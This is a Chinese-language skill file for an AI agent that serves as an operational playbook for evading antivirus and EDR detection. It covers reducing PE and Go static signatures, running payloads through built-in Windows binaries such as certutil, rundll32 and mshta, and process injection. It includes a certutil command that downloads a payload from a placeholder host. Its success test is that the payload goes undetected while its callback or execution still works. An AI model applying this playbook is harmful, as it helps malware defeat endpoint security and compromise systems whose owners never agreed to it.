---
name: rift-lolbas
description: 静态对抗与 LOLBAS：PE/Go 静态特征、签名与熵、LOLBAS 白名单执行、进程注入。载荷被静态查杀、需要白名单二进制执行，或要做进程注入时。不用：AMSI/ETW（用 rift-amsi）、webshell（用 rift-webshell）。
metadata:
  author: wzzbl
  parent: rift-evasion
  tags: [rift, leaf, rift-evasion]
  keys: ["LOLBAS", "静态特征", "PE", "Go", "签名", "注入"]
---

# rift-lolbas · 静态对抗与 LOLBAS

PE/Go 静态特征、签名与熵、LOLBAS 白名单执行、进程注入。

**父技能**：`rift-evasion`　｜　**关键词**：LOLBAS、静态特征、PE、Go、签名、注入

## 作业四步

1. **定位** —— 先定检测面：PE 头/节区/字符串/导入、Go 构建信息、签名与熵。
2. **最小动作** —— 静态层减特征；执行层换 LOLBAS 或注入；每次只改一层并复测。
3. **判定** —— 交改前/改后特征对比、执行链、查杀结果、仍暴露的检测面。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 检测面 | 先看什么 | 减特征手法 |
| --- | --- | --- |
| PE 静态 | 节区名、导入、字符串、熵、签名 | 改节区/导入、去字符串、加签/换编译器 |
| Go 静态 | 构建信息、包路径、字符串表 | `-ldflags -s -w`、改模块路径、分阶段 |
| 行为 | 进程链、命令行、文件/注册表 | LOLBAS 白名单、参数拆分 |
| 内存 | 注入方式、内存属性 | 换注入原语、去 RWX |
| 签名 | 无签名/过期/不受信 | 合法签名、白利用 |

## 最小可执行串

```bash
# PE 静态
file SAMPLE
rabin2 -I SAMPLE
objdump -p SAMPLE | sed -n '/Import Tables/,$p'
strings -n 6 SAMPLE | grep -iE 'http|cmd|powershell|mutex'

# Go 构建信息
go version -m SAMPLE
strings -n 8 SAMPLE | grep -E 'go1\.|/pkg/|main\.'

# LOLBAS 候选
# 以系统自带二进制执行：certutil、rundll32、regsvr32、mshta、wmic、bitsadmin
certutil -urlcache -split -f http://OAST_DOMAIN/p.bin p.bin
```

## 判据

- `hit`：改后本地查杀不命中，且行为仍达成（回连/执行）
- 查杀结果用同一引擎/规则版本对照，改前应命中
- 只改字符串/加壳不等于通过：要看行为面与内存面
- 记录仍暴露的检测面（导入、命令行、网络）

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 静态过了行为被拦 | 转 `rift-edr` 的遥测面 |
| Go 特征被盯 | 换构建参数/去模块路径/分阶段加载 |
| 白利用被拦 | 换 LOLBAS 二进制/参数形式 |
| 注入被拦 | 换原语（见 `injection.md`） |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `SAMPLE` | 样本路径 |
| `PAYLOAD` | 载荷 |
| `AV` | 杀软产品 |
| `EDR` | EDR 产品 |
| `PROCESS` | 进程名 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/pe-go.md`
- `references/injection.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
